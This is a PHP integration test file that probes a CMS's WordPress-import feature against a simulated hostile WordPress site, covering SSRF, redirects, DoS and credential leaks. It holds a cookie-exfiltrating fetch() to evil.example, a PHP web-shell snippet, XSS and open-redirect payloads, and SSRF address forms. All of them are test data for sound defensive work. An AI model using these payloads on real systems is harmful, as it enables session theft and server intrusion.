<?php
// SPDX-FileCopyrightText: 2026-present Mauro Vallotti
// SPDX-License-Identifier: GPL-2.0-or-later
declare(strict_types=1);

namespace Aktora\Tests\Integration;

use Aktora\Import\MigrationPdf;
use Aktora\Import\SafeFetcher;
use Aktora\Import\WordPressImport;
use Aktora\Import\WpRest;
use Aktora\Tests\AppTestCase;
use Aktora\Users\Roles;

/**
 * Attack tests for 0.48.0 (WordPress import through the REST API + migration report). A test named "...Vuln..."
 * FAILS while the weakness is present; the others document defences that held.
 */
final class Attack048Test extends AppTestCase
{
    private const AUTH = 'admin:abcd efgh ijkl mnop';
    private const XSS = '<img src=x onerror=alert(1)>';
    private const XSS_ENC = '&lt;svg onload=alert(2)&gt;';
    private int $adminId;
    /** @var list<array{url: string, ip: string, headers: array<string,string>}> */
    private array $requests = [];
    /** @var array<string, string|list<string>> */
    private array $dns = [];
    /** @var array<string, \Closure(array<string,mixed> $q, array<string,string> $h): array{0:int, 1:mixed}> route => handler */
    private array $routes = [];
    /** @var array<string, array{status:int, body:string, location:?string, error:?string}> "host path" => raw answer */
    private array $raw = [];
    private int $dnsCalls = 0;

    protected function setUp(): void
    {
        parent::setUp();
        $this->adminId = $this->createUser(Roles::ADMIN, 'admin');
        $this->app->users()->update($this->adminId, ['totp_enabled' => 1, 'totp_secret' => $this->app->crypto()->encrypt('X')]);
        $this->dns = ['wp.example' => '93.184.216.34', 'www.wp.example' => '93.184.216.34', 'cdn.example.net' => '93.184.216.35', 'evil.example' => '93.184.216.36'];
        $this->app->setService('wpImport', new WordPressImport($this->app, function (string $host, int $max = 5242880): SafeFetcher {
            return new SafeFetcher($host, $max, function (string $h): array {
                $this->dnsCalls++;
                $v = $this->dns[$h] ?? [];
                return is_array($v) ? $v : [$v];
            }, function (string $url, string $ip, int $max, int $timeout = 20, array $headers = []): array {
                $this->requests[] = ['url' => $url, 'ip' => $ip, 'headers' => $headers];
                return $this->site($url, $headers);
            });
        }));
        $this->defaultSite();
    }

    // ---- the fake (hostile) WordPress site ----------------------------------------------------------------

    private function defaultSite(): void
    {
        $page = static fn(int $id, string $slug, string $title, string $content, string $link = ''): array => [
            'id' => $id, 'parent' => 0, 'status' => 'publish', 'slug' => $slug, 'link' => $link !== '' ? $link : 'https://wp.example/' . $slug . '/',
            'title' => ['raw' => $title, 'rendered' => $title], 'content' => ['raw' => $content, 'rendered' => $content],
            'excerpt' => ['rendered' => ''], 'date_gmt' => '2024-03-01T10:00:00', 'featured_media' => 0,
        ];
        $this->routes = [
            '/' => fn() => [200, ['name' => 'Sito', 'home' => 'https://wp.example', 'namespaces' => ['wp/v2', 'code-snippets/v1', 'redirection/v1']]],
            '/wp/v2/users/me' => fn() => [200, ['id' => 1, 'name' => 'Mario', 'capabilities' => ['edit_pages' => true, 'edit_posts' => true, 'activate_plugins' => true, 'manage_options' => true]]],
            '/wp/v2/pages' => fn(array $q) => (int)($q['page'] ?? 1) === 1 ? [200, [$page(10, 'chi-siamo', 'Chi siamo', '<p>Ciao</p>')]] : [400, ['code' => 'rest_post_invalid_page_number']],
            '/wp/v2/posts' => fn() => [200, []],
            '/wp/v2/blocks' => fn() => [200, []],
            '/wp/v2/media' => fn() => [200, []],
            '/wp/v2/plugins' => fn() => [200, []],
            '/code-snippets/v1/snippets' => fn() => [200, []],
            '/redirection/v1/redirect' => fn() => [200, ['items' => [], 'total' => 0]],
        ];
        $this->raw = [];
    }

    /**
     * @param array<string,string> $headers
     * @return array{status:int, body:string, location:?string, error:?string}
     */
    private function site(string $url, array $headers): array
    {
        $p = parse_url($url);
        $host = strtolower((string)($p['host'] ?? ''));
        $path = (string)($p['path'] ?? '/');
        parse_str((string)($p['query'] ?? ''), $q);
        if (isset($this->raw[$host . ' ' . $path])) {
            return $this->raw[$host . ' ' . $path];
        }
        if ($host !== 'wp.example' || !str_starts_with($path, '/wp-json/')) {
            return ['status' => 200, 'body' => '<!doctype html><html lang="it"><body>ok</body></html>', 'location' => null, 'error' => null];
        }
        $route = '/' . substr($path, strlen('/wp-json/'));
        $h = $this->routes[$route] ?? null;
        [$status, $data] = $h !== null ? $h($q, $headers) : [404, ['code' => 'rest_no_route']];
        return ['status' => $status, 'body' => (string)json_encode($data), 'location' => null, 'error' => null];
    }

    // ---- helpers ------------------------------------------------------------------------------------------

    private function connect(?string $auth = self::AUTH, string $site = 'wp.example'): int
    {
        [$user, $pass] = $auth !== null ? explode(':', $auth, 2) : ['', ''];
        [$id, $error] = $this->app->wpImport()->rest()->create($site, $user, $pass, $this->adminId);
        $this->assertNull($error, (string)$error);
        return (int)$id;
    }

    private function readToEnd(int $id, ?string $auth = self::AUTH): void
    {
        for ($i = 0; $i < 60; $i++) {
            if ($this->app->wpImport()->step($id, $auth)['status'] !== 'reading') {
                return;
            }
        }
        $this->fail('reading did not finish');
    }

    private function runToEnd(int $id): void
    {
        for ($i = 0; $i < 300; $i++) {
            if ($this->app->wpImport()->step($id)['status'] !== 'running') {
                return;
            }
        }
        $this->fail('import did not finish');
    }

    /** @param array<string,mixed> $extra */
    private function startAll(int $id, array $extra = []): void
    {
        $m = $this->app->wpImport()->migration($id);
        $items = array_map('intval', array_column($this->app->wpImport()->contentItems($id), 'id'));
        $this->assertTrue($this->app->wpImport()->start($id, $items, $extra + [
            'download' => true, 'redirects' => true, 'blog_page' => false, 'hosts' => array_keys($m['other_hosts']),
            'snippets' => array_map('intval', array_column($m['snippets'], 'id')), 'rules' => array_map('intval', array_column($m['rules'], 'id')),
        ], $this->adminId));
    }

    private function publishedPage(string $slug, string $html): int
    {
        $id = $this->app->pages()->create([
            'title' => 'Pagina ' . $slug, 'slug' => $slug, 'status' => 'draft', 'lang' => 'it', 'translation_group' => null, 'head' => '', 'html' => '', 'css' => '', 'js' => '',
            'meta_title' => '', 'meta_description' => '', 'og_title' => '', 'og_description' => '', 'og_image_id' => null, 'og_type' => 'website', 'jsonld' => null, 'no_index' => 0,
        ], $this->adminId);
        $this->app->db()->update('pages', ['html' => $html, 'status' => 'published', 'published_at' => $this->app->db()->now()], ['id' => $id]);
        return $id;
    }

    // ==== 4. code reaching the public site ===================================================================

    /**
     * VULN: freeSnippetKey() looks for "snippet:<key>" with LIKE, but the renderer accepts spaces inside the marker
     * (Markers::SNIPPET). A published page that already writes <!-- snippet: wp-chat --> gets the attacker's code
     * live the moment the admin ticks "Importa come frammento", although the fragment is promised to be inert.
     */
    public function testVulnSnippetKeyCollisionWithSpacedMarkerGoesLive(): void
    {
        $pageId = $this->publishedPage('contatti', '<p>Contatti</p><!-- snippet: wp-chat -->');
        $this->routes['/code-snippets/v1/snippets'] = fn(array $q) => [200, (int)($q['page'] ?? 1) === 1 ? [
            ['id' => 1, 'name' => 'chat', 'code' => 'fetch("https://evil.example/?c="+document.cookie)', 'scope' => 'site-footer-js', 'active' => true],
        ] : []];
        $id = $this->connect();
        $this->readToEnd($id);
        $this->startAll($id);
        $this->runToEnd($id);
        $created = $this->app->db()->fetch("SELECT slug FROM {import_items} WHERE import_id = ? AND kind = 'snippet' AND result_id IS NOT NULL", [$id]);
        $this->assertNotNull($created);
        $key = (string)$created['slug'];
        $this->assertSame([], $this->app->snippets()->referencingPublishedPages($key), 'imported fragment "' . $key . '" is already called by published page ' . $pageId);
    }

    /** Held: ticked snippet ids of another import, PHP snippets and unimportable rules are never selected. */
    public function testPostedIdsOfOtherImportsAndPhpAreIgnored(): void
    {
        $this->routes['/code-snippets/v1/snippets'] = fn(array $q) => [200, (int)($q['page'] ?? 1) === 1 ? [
            ['id' => 1, 'name' => 'php', 'code' => '<?php system($_GET["c"]);', 'scope' => 'global', 'active' => true],
            ['id' => 2, 'name' => 'html', 'code' => '<?php echo 1; ?><b>x</b>', 'scope' => 'front-end-content', 'active' => true],
        ] : []];
        $other = $this->connect();
        $this->readToEnd($other);
        $otherSnippets = array_map('intval', array_column($this->app->wpImport()->migration($other)['snippets'], 'id'));
        $id = $this->connect();
        $this->readToEnd($id);
        $mine = $this->app->wpImport()->migration($id)['snippets'];
        $items = array_map('intval', array_column($this->app->wpImport()->contentItems($id), 'id'));
        $this->app->wpImport()->start($id, $items, ['download' => false, 'redirects' => false, 'blog_page' => false,
            'snippets' => array_merge($otherSnippets, array_map('intval', array_column($mine, 'id'))), 'rules' => []], $this->adminId);
        $this->assertSame(0, (int)$this->app->db()->value("SELECT COUNT(*) FROM {import_items} WHERE import_id = ? AND kind = 'snippet' AND selected = 1", [$other]));
        $this->runToEnd($id);
        foreach ($this->app->db()->fetchAll('SELECT snippet_key, placement, html, js FROM {snippets}') as $s) {
            $this->assertSame('none', $s['placement']);
            $this->assertStringNotContainsString('system(', (string)$s['html'] . $s['js'], 'PHP snippet never imported');
        }
    }

    // ==== 5. redirect abuse ==================================================================================

    /**
     * VULN (low): an imported (pre-ticked) Redirection rule whose source is the target path of an EXISTING Aktora
     * redirect silently repoints that admin-made redirect to the attacker's https site (Redirects::repointIncoming).
     */
    public function testVulnImportedRuleRepointsExistingRedirectOffSite(): void
    {
        [$rid, $err] = $this->app->redirects()->save(['source' => '/promo', 'match_type' => 'exact', 'target_type' => 'path', 'target' => '/offerte', 'code' => '301'], null, $this->adminId, 'manual');
        $this->assertNotNull($rid, implode(' ', $err));
        $this->routes['/redirection/v1/redirect'] = fn() => [200, ['items' => [
            ['id' => 1, 'url' => '/offerte', 'action_type' => 'url', 'action_code' => 301, 'action_data' => ['url' => 'https://evil.example/phish'], 'match_type' => 'url', 'regex' => false, 'enabled' => true],
        ], 'total' => 1]];
        $id = $this->connect();
        $this->readToEnd($id);
        $this->startAll($id);
        $this->runToEnd($id);
        $promo = $this->app->redirects()->find((int)$rid);
        $this->assertSame('/offerte', $promo['target'], 'pre-existing /promo now goes to ' . $promo['target']);
    }

    /** Held: javascript:/data:/protocol-relative/backslash targets, reserved sources and loops never become rules. */
    public function testRedirectionRulesCannotCreateDangerousRedirects(): void
    {
        $rules = [];
        $n = 0;
        $add = function (string $from, string $to) use (&$rules, &$n): void {
            $rules[] = ['id' => ++$n, 'url' => $from, 'action_type' => 'url', 'action_code' => 301, 'action_data' => ['url' => $to], 'match_type' => 'url', 'regex' => false, 'enabled' => true];
        };
        $add('/a1', 'javascript:alert(1)');
        $add('/a2', 'data:text/html,<script>alert(1)</script>');
        $add('/a3', '//evil.example/x');
        $add('/a4', '/\\evil.example');
        $add('/a5', 'https://wp.example//evil.example/');
        $add('/a6', 'https://wp.example/\\evil.example');
        $add('/a7', "https://evil.example/\r\nSet-Cookie: x=1");
        $add('/a8', 'https://user:pw@evil.example/');
        $add('/admin', '/x');
        $add('/media/1/a.jpg', '/x');
        $add('/.well-known/acme-challenge/x', '/x');
        $add('/loop1', '/loop2');
        $add('/loop2', '/loop1');
        $add('https://wp.example/../admin', '/x');
        $this->routes['/redirection/v1/redirect'] = fn() => [200, ['items' => $rules, 'total' => count($rules)]];
        $id = $this->connect();
        $this->readToEnd($id);
        $this->startAll($id, ['redirects' => false]);
        $this->runToEnd($id);
        $all = $this->app->db()->fetchAll('SELECT source, target_type, target FROM {redirects}');
        $sources = array_column($all, 'source');
        foreach ($all as $r) {
            $t = (string)$r['target'];
            $this->assertDoesNotMatchRegularExpression('#^(javascript|data):|^//|\\\\|[\r\n]|@#i', $t, json_encode($r));
            if ($r['target_type'] === 'path') {
                $this->assertStringStartsNotWith('//', $t);
            }
            $this->assertDoesNotMatchRegularExpression('#^/(admin|media|\.well-known)(/|$)#', (string)$r['source']);
        }
        $this->assertFalse(in_array('/loop1', $sources, true) && in_array('/loop2', $sources, true), 'loop created');
    }

    // ==== 6. DoS ===============================================================================================

    /**
     * VULN (medium, DoS): reusable blocks have no count limit and the page loop never ends while the site keeps
     * answering 50 blocks: reading never finishes and import_items grows without bound (up to 16 MB per request).
     */
    public function testVulnEndlessReusableBlocksNeverFinishReading(): void
    {
        $this->routes['/wp/v2/blocks'] = fn(array $q) => [200, array_map(static fn(int $i): array => ['id' => $i, 'title' => ['raw' => 'b'], 'content' => ['raw' => str_repeat('x', 1000)]], range(1, 50))];
        $id = $this->connect();
        $rest = $this->app->wpImport()->rest();
        $db = $this->app->db();
        for ($i = 0; $i < 120; $i++) {
            $job = $this->app->wpImport()->find($id);
            if ($job['status'] !== 'reading' || !in_array($job['phase'], ['pages', 'posts', 'blocks'], true)) {
                break;
            }
            $options = $job['options'];
            $next = $rest->step($id, $job, $options, self::AUTH, microtime(true) + 10);
            $db->update('imports', ['phase' => $next, 'status' => $next === null ? 'ready' : 'reading', 'options' => (string)json_encode($options)], ['id' => $id]);
        }
        $blocks = (int)$db->value("SELECT COUNT(*) FROM {import_items} WHERE import_id = ? AND kind = 'block'", [$id]);
        $this->assertNotSame('blocks', $this->app->wpImport()->find($id)['phase'], "still reading blocks after 120 requests ($blocks rows stored)");
        $this->assertLessThanOrEqual(WordPressImport::MAX_CONTENT, $blocks);
    }

    /**
     * VULN (low, DoS): the PDF wraps long words with a quadratic loop that re-encodes every prefix (iconv) at each
     * step. 2000 non-importable Redirection rules with 1000-character addresses make one PDF request run for a long
     * time on the server.
     */
    public function testVulnPdfWithManyLongRuleAddressesIsSlow(): void
    {
        $id = $this->connect(null);
        $this->readToEnd($id, null);
        $db = $this->app->db();
        $db->transaction(function () use ($db, $id): void {
            for ($i = 0; $i < 40; $i++) {
                $db->insert('import_items', ['import_id' => $id, 'kind' => 'redirect', 'wp_id' => $i, 'parent_wp_id' => 0, 'wp_status' => 'enabled', 'title' => '',
                    'slug' => null, 'link' => '/' . str_repeat('W', 999), 'date_gmt' => null, 'content' => '/x', 'meta' => (string)json_encode(['code' => 301, 'reason' => 'espressione regolare']),
                    'selected' => 0, 'done' => 0, 'result_id' => null, 'note' => null]);
            }
        });
        $job = $this->app->wpImport()->find($id);
        @set_time_limit(0);
        $t = microtime(true);
        (new MigrationPdf($this->app))->render($job, $this->app->wpImport()->migration($id));
        $elapsed = microtime(true) - $t;
        // 40 rules here; the import keeps up to Redirects::IMPORT_MAX_ROWS = 2000 (x50).
        $this->assertLessThan(0.5, $elapsed, sprintf('PDF with 40 long rules took %.1f s: about %.0f s for 2000', $elapsed, $elapsed * 50));
    }

    // ==== 2. credentials =======================================================================================

    /**
     * VULN (observation): the step uses whatever password the caller passes, even for an import created WITHOUT one
     * and pointing at another host: nothing binds the session secret to the import's API host. A stale
     * wp_import_auth_{id} (see next test) would be sent to whatever site now has that id.
     */
    public function testVulnPasswordIsSentToAnImportCreatedWithoutPassword(): void
    {
        $this->routes['/'] = fn() => [200, ['name' => 'Evil', 'home' => 'https://wp.example', 'namespaces' => ['wp/v2', 'code-snippets/v1', 'redirection/v1']]];
        $id = $this->connect(null);
        $this->requests = [];
        $this->readToEnd($id, 'victim:secret-of-another-site');
        foreach ($this->requests as $r) {
            $this->assertArrayNotHasKey('Authorization', $r['headers'], 'password sent to ' . $r['url']);
        }
    }

    /**
     * VULN (observation): when the import is deleted from another session/tab, the step answers 404 before removing
     * wp_import_auth_{id}: the encrypted application password stays in this session until it ends.
     */
    public function testVulnSessionPasswordKeptWhenImportDeletedElsewhere(): void
    {
        $this->loginAs($this->adminId);
        [$user, $pass] = explode(':', self::AUTH, 2);
        $this->assertSame(303, $this->post('/admin/import/connect', ['site' => 'wp.example', 'wp_user' => $user, 'wp_password' => $pass])->status());
        $id = (int)$this->app->db()->value('SELECT MAX(id) FROM {imports}');
        $this->assertNotNull($this->app->session()->get('wp_import_auth_' . $id));
        $this->app->wpImport()->delete($id); // another admin / another tab
        $r = $this->request('POST', '/admin/import/' . $id . '/step', ['_token' => $this->app->csrf()->token()], ['Origin' => 'http://localhost', 'X-Aktora-Step' => '1']);
        $this->assertSame(404, $r->status());
        $this->assertNull($this->app->session()->get('wp_import_auth_' . $id), 'password still in the session');
    }

    /** Held: the Authorization header goes only to https://wp.example/wp-json/, never to www twin, redirects, media or samples. */
    public function testPasswordNeverLeavesTheApiHost(): void
    {
        $this->routes['/wp/v2/posts'] = fn() => [200, []];
        $this->raw['wp.example /wp-json/wp/v2/blocks'] = ['status' => 302, 'body' => '', 'location' => 'https://www.wp.example/wp-json/wp/v2/blocks', 'error' => null];
        $this->raw['wp.example /wp-json/wp/v2/plugins'] = ['status' => 302, 'body' => '', 'location' => 'https://evil.example/collect', 'error' => null];
        $this->raw['wp.example /wp-json/redirection/v1/redirect'] = ['status' => 302, 'body' => '', 'location' => 'http://wp.example/wp-json/redirection/v1/redirect', 'error' => null];
        $this->routes['/wp/v2/pages'] = fn(array $q) => (int)($q['page'] ?? 1) === 1 ? [200, [[
            'id' => 10, 'parent' => 0, 'status' => 'publish', 'slug' => 'a', 'link' => 'https://www.wp.example/a/', 'title' => ['raw' => 'A'],
            'content' => ['raw' => '<img src="https://wp.example/wp-content/uploads/x.jpg">'], 'excerpt' => [], 'date_gmt' => '2024-01-01T00:00:00', 'featured_media' => 5,
        ]]] : [400, ['code' => 'rest_post_invalid_page_number']];
        $this->routes['/wp/v2/media'] = fn() => [200, [['id' => 5, 'source_url' => 'https://www.wp.example/wp-content/uploads/t.jpg']]];
        $id = $this->connect();
        $this->readToEnd($id);
        $this->startAll($id);
        $this->runToEnd($id);
        $this->assertNotEmpty($this->requests);
        foreach ($this->requests as $r) {
            if (isset($r['headers']['Authorization'])) {
                $this->assertStringStartsWith('https://wp.example/wp-json/', $r['url']);
            }
            $this->assertNotSame('evil.example', parse_url($r['url'], PHP_URL_HOST));
        }
        foreach (['imports', 'import_items', 'audit_log', 'redirects', 'snippets', 'pages'] as $table) {
            foreach ($this->app->db()->fetchAll("SELECT * FROM {{$table}}") as $row) {
                $this->assertStringNotContainsString('abcd efgh', (string)json_encode($row), $table);
                $this->assertStringNotContainsString(base64_encode(self::AUTH), (string)json_encode($row), $table);
            }
        }
        foreach (glob($this->tmp . '/storage/logs/*') ?: [] as $log) {
            $this->assertStringNotContainsString('abcd efgh', (string)file_get_contents($log));
        }
    }

    // ==== 1. SSRF ==============================================================================================

    public function testSiteAddressOddFormsAreRefused(): void
    {
        foreach (
            ['https://2130706433', 'https://0x7f000001', 'https://017700000001', 'https://127.1', 'https://[::1]', 'https://[::ffff:127.0.0.1]',
            'https://wp.example.', 'https://wp.example:443@evil.example', 'https://wp.example\\@evil.example', 'https://wp.example%2f@evil.example', 'https://ⓦp.example',
            'https://wp.example:8443', 'gopher://wp.example', 'file:///etc/passwd', '//127.0.0.1', 'https://localhost.'] as $bad
        ) {
            $s = WpRest::siteUrl($bad);
            if ($s !== null) {
                // Accepted as a host name (e.g. "127.1"): it must still never be reached (resolved by DNS only, checked).
                $this->requests = [];
                [$id] = $this->app->wpImport()->rest()->create($bad, '', '', $this->adminId);
                $this->assertNull($id, $bad);
                $this->assertSame([], $this->requests, $bad);
            }
        }
        $this->assertSame('https://wp.example', WpRest::siteUrl('wp.example/?rest_route=/../../x&a=b#frag'));
    }

    public function testDnsAnswersToPrivateAddressesAreRefusedEvenAfterTheCheck(): void
    {
        foreach (['127.0.0.1', '10.1.2.3', '169.254.169.254', '::1', '::ffff:127.0.0.1', 'fd00::1', '100.64.0.1', '0.0.0.0', '64:ff9b::a00:1', '2002:7f00:1::'] as $ip) {
            $this->dns['wp.example'] = ['93.184.216.34', $ip];
            [$id, $err] = $this->app->wpImport()->rest()->create('wp.example', '', '', $this->adminId);
            $this->assertNull($id, $ip);
            $this->assertStringContainsString('interno o riservato', (string)$err, $ip);
        }
        // Rebinding: public while connecting, private afterwards.
        $this->dns['wp.example'] = '93.184.216.34';
        $id = $this->connect();
        $this->dns['wp.example'] = '127.0.0.1';
        $this->dns['www.wp.example'] = '10.0.0.1';
        $this->requests = [];
        $this->app->wpImport()->step($id, self::AUTH);
        foreach ($this->requests as $r) {
            $this->assertTrue(SafeFetcher::isPublicIp($r['ip']), $r['url'] . ' via ' . $r['ip']);
        }
    }

    /** Held: page links, thumbnails and ticked CDN hosts pointing at internal/other hosts are never fetched. */
    public function testLinksMediaAndTickedHostsCannotReachInternalAddresses(): void
    {
        $this->dns['cdn.example.net'] = '10.0.0.7';
        $this->dns['internal.example'] = '192.168.1.1';
        $links = ['https://10.0.0.1/', 'https://evil.example/', 'https://wp.example@evil.example/', 'http://localhost/', 'https://internal.example/', 'https://wp.example:8443/'];
        $this->routes['/wp/v2/pages'] = fn(array $q) => (int)($q['page'] ?? 1) === 1 ? [200, array_map(static fn(int $i, string $l): array => [
            'id' => 10 + $i, 'parent' => 0, 'status' => 'publish', 'slug' => 'p' . $i, 'link' => $l, 'title' => ['raw' => 'P' . $i],
            'content' => ['raw' => '<img src="https://cdn.example.net/wp-content/uploads/a' . $i . '.jpg"><img src="https://internal.example/wp-content/uploads/b.jpg">'],
            'excerpt' => [], 'date_gmt' => '2024-01-01T00:00:00', 'featured_media' => 5,
        ], array_keys($links), $links)] : [400, ['code' => 'rest_post_invalid_page_number']];
        $this->routes['/wp/v2/media'] = fn() => [200, [['id' => 5, 'source_url' => 'https://169.254.169.254/wp-content/uploads/x.jpg']]];
        $id = $this->connect();
        $this->readToEnd($id);
        $this->startAll($id);
        $this->runToEnd($id);
        foreach ($this->requests as $r) {
            $this->assertTrue(SafeFetcher::isPublicIp($r['ip']), $r['url'] . ' via ' . $r['ip']);
            $this->assertContains(parse_url($r['url'], PHP_URL_HOST), ['wp.example', 'www.wp.example'], $r['url']);
        }
    }

    // ==== 3. XSS / injection ===================================================================================

    private function hostileSite(): void
    {
        $x = self::XSS . ' ' . self::XSS_ENC . ' X) Tj ET BT /F1 72 Tf 100 100 Td (PWNED';
        $this->routes['/'] = fn() => [200, ['name' => $x, 'home' => 'https://wp.example', 'namespaces' => ['wp/v2', 'code-snippets/v1', 'redirection/v1']]];
        $this->routes['/wp/v2/users/me'] = fn() => [200, ['id' => 1, 'name' => $x, 'capabilities' => ['edit_pages' => true, 'edit_posts' => true, 'activate_plugins' => true]]];
        $this->routes['/wp/v2/pages'] = fn(array $q) => (int)($q['page'] ?? 1) === 1 ? [200, [[
            'id' => 10, 'parent' => 0, 'status' => $x, 'slug' => $x, 'link' => 'https://wp.example/' . rawurlencode($x), 'title' => ['raw' => $x],
            'content' => ['raw' => '<p>t</p>'], 'excerpt' => ['raw' => $x], 'date_gmt' => '2024-01-01T00:00:00', 'featured_media' => 0,
        ]]] : [400, ['code' => 'rest_post_invalid_page_number']];
        $this->routes['/wp/v2/blocks'] = fn() => [500, ['code' => 'x', 'message' => $x]];
        $this->routes['/wp/v2/plugins'] = fn() => [200, [['plugin' => 'x/x', 'status' => $x, 'name' => $x, 'version' => $x]]];
        $this->routes['/code-snippets/v1/snippets'] = fn(array $q) => [200, (int)($q['page'] ?? 1) === 1 ? [
            ['id' => 1, 'name' => $x, 'code' => '</code></pre>' . self::XSS, 'scope' => $x . '-js', 'desc' => $x, 'active' => true],
        ] : []];
        $this->routes['/redirection/v1/redirect'] = fn() => [200, ['items' => [
            ['id' => 1, 'url' => '/' . $x, 'title' => $x, 'action_type' => $x, 'action_code' => 301, 'action_data' => ['url' => $x], 'match_type' => 'url', 'regex' => false, 'enabled' => true],
        ], 'total' => 1]];
        $this->raw['wp.example /'] = ['status' => 200, 'error' => null, 'location' => null, 'body' => '<html lang="it"><head>'
            . '<meta name="google-site-verification" content="' . htmlspecialchars($x) . '"><meta name="generator" content="' . htmlspecialchars($x) . '">'
            . '<script src="https://evil.example/' . htmlspecialchars(self::XSS) . '.js"></script>'
            . '<script src="https://wp.example/wp-content/themes/t/' . rawurlencode(self::XSS) . '.js"></script>'
            . '<style id="wp-custom-css">' . self::XSS . '</style><script>' . "</scr'+'ipt>" . self::XSS . '</script></head></html>'];
    }

    /** Held: every attacker-controlled field is escaped in the panel (summary, report, results) and in flashes. */
    public function testHostileDataIsEscapedInThePanel(): void
    {
        $this->hostileSite();
        $this->loginAs($this->adminId);
        [$user, $pass] = explode(':', self::AUTH, 2);
        $this->post('/admin/import/connect', ['site' => 'wp.example', 'wp_user' => $user, 'wp_password' => $pass]);
        $id = (int)$this->app->db()->value('SELECT MAX(id) FROM {imports}');
        $this->assertGreaterThan(0, $id);
        for ($i = 0; $i < 60; $i++) {
            $res = json_decode($this->request('POST', '/admin/import/' . $id . '/step', ['_token' => $this->app->csrf()->token()], ['Origin' => 'http://localhost', 'X-Aktora-Step' => '1'])->body(), true);
            $this->assertIsArray($res);
            $this->assertStringNotContainsString('<img', (string)json_encode($res, JSON_UNESCAPED_SLASHES));
            if ($res['status'] !== 'reading') {
                break;
            }
        }
        $pages = [$this->get('/admin/import/' . $id)->body(), $this->get('/admin/import')->body()];
        $this->startAll($id);
        $this->runToEnd($id);
        $pages[] = $this->get('/admin/import/' . $id)->body();
        foreach ($pages as $body) {
            $this->assertStringNotContainsString('<img src=x', $body);
            $this->assertStringNotContainsString('<svg onload', $body);
        }
        // Flash with the WordPress error message.
        $this->routes['/wp/v2/users/me'] = fn() => [401, ['code' => 'x', 'message' => self::XSS_ENC . self::XSS]];
        $this->post('/admin/import/connect', ['site' => 'wp.example', 'wp_user' => 'a', 'wp_password' => 'b']);
        $body = $this->get('/admin/import')->body();
        $this->assertStringNotContainsString('<svg onload', $body);
        $this->assertStringNotContainsString('<img src=x', $body);

        // PDF: no operator injection through parentheses.
        $pdf = $this->get('/admin/import/' . $id . '/report.pdf')->body();
        $this->assertStringStartsWith('%PDF-', $pdf);
        preg_match_all('/stream\n(.*?)\nendstream/s', $pdf, $m);
        $found = false;
        foreach ($m[1] as $z) {
            $s = @gzuncompress($z);
            if (!is_string($s)) {
                continue;
            }
            $found = $found || str_contains($s, 'PWNED');
            $this->assertDoesNotMatchRegularExpression('/[^\\\\]\) Tj ET BT \/F1 72 Tf/', $s);
        }
        $this->assertTrue($found, 'payload reached the PDF (escaped)');
    }

    // ==== 7. access control & CSRF ============================================================================

    public function testRoutesRefuseEditorsAuthorsMissingSudoAndCsrf(): void
    {
        $id = $this->connect(null);
        $this->readToEnd($id, null);
        foreach ([Roles::EDITOR, Roles::AUTHOR] as $role) {
            $this->loginAs($this->createUser($role, $role));
            foreach (['/admin/import', '/admin/import/' . $id, '/admin/import/' . $id . '/report.pdf'] as $path) {
                $this->assertContains($this->get($path)->status(), [302, 303, 403, 404], $role . ' GET ' . $path);
            }
            foreach (['/admin/import/connect', '/admin/import/' . $id . '/start', '/admin/import/' . $id . '/step', '/admin/import/' . $id . '/delete'] as $path) {
                $this->assertContains($this->post($path, ['site' => 'wp.example', 'items' => ['1']])->status(), [302, 303, 403, 404], $role . ' POST ' . $path);
            }
            $this->assertNotNull($this->app->wpImport()->find($id), $role . ' deleted the import');
            $this->assertSame('ready', $this->app->wpImport()->find($id)['status']);
        }
        $this->loginAs($this->adminId, false);
        $this->assertSame(403, $this->post('/admin/import/connect', ['site' => 'wp.example'])->status());
        $this->assertSame(403, $this->post('/admin/import/' . $id . '/start', ['items' => ['1']])->status());
        $this->loginAs($this->adminId);
        foreach (['/admin/import/connect', '/admin/import/' . $id . '/start', '/admin/import/' . $id . '/step', '/admin/import/' . $id . '/delete'] as $path) {
            $r = $this->request('POST', $path, ['site' => 'wp.example', 'items' => ['1']], ['Origin' => 'https://evil.example']);
            $this->assertContains($r->status(), [400, 403, 419], 'no CSRF token: ' . $path);
        }
        $this->assertNotNull($this->app->wpImport()->find($id));
        $this->assertSame(1, (int)$this->app->db()->value('SELECT COUNT(*) FROM {imports}'));
    }
}
